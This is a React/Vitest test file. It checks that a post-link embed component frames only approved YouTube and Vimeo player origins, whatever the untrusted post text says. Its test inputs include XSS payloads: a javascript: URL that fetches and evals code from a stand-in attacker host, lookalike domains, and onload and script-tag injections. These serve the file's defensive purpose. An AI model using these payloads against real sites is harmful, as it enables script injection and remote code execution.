import { render } from '@testing-library/react';
import { describe, expect, it, vi } from 'vitest';
import { PostLinkEmbeds } from './PostLinkEmbeds';
import { VIDEO_EMBED_FRAME_ORIGINS } from './Providers/Provider.constants';

vi.mock('@/hooks/useOgMetadata/useOgMetadata', () => ({
  useOgMetadata: () => ({ metadata: null, isLoading: false, error: null }),
}));

/**
 * Post text is untrusted. A provider that copies any part of it into a frame's `src` is how a
 * `javascript:` payload or a same-origin page ends up running with the player's permissions, so
 * whatever the content, every frame the embeds render must point at a listed player origin.
 */
describe('PostLinkEmbeds frame origins', () => {
  const contents = [
    'https://www.youtube.com/watch?v=dQw4w9WgXcQ',
    'https://youtu.be/dQw4w9WgXcQ?t=42',
    'https://vimeo.com/123456789#t=1m2s',
    "gm javascript:fetch('//evil.example/x').then(r=>r.text()).then(eval)//HTTPs://player.twitch.tv/abc",
    'javascript://youtube.com/watch?v=dQw4w9WgXcQ%0aalert(1)',
    'https://evil.example/?youtube.com/embed/dQw4w9WgXcQ',
    'https://youtube.com.evil.example/watch?v=dQw4w9WgXcQ',
    'https://youtube.com/watch?v=dQw4w9WgXcQ&t=1"onload="alert(1)',
    'https://vimeo.com/123456#t=1s"><script>alert(1)</script>',
    'https://player.vimeo.com/video/123456?h=1&url=https://evil.example',
  ];

  it.each(contents)('frames only a listed player origin for %s', (content) => {
    const { container } = render(<PostLinkEmbeds content={content} />);

    for (const frame of Array.from(container.querySelectorAll('iframe'))) {
      const src = frame.getAttribute('src') ?? '';
      expect(VIDEO_EMBED_FRAME_ORIGINS).toContain(new URL(src).origin);
    }
  });

  it('still embeds the YouTube and Vimeo players', () => {
    const { container: youtube } = render(<PostLinkEmbeds content="https://youtu.be/dQw4w9WgXcQ" />);
    const { container: vimeo } = render(<PostLinkEmbeds content="https://vimeo.com/123456789" />);

    expect(youtube.querySelector('iframe')).toHaveAttribute(
      'src',
      'https://www.youtube-nocookie.com/embed/dQw4w9WgXcQ?enablejsapi=1',
    );
    expect(vimeo.querySelector('iframe')).toHaveAttribute('src', 'https://player.vimeo.com/video/123456789');
  });
});
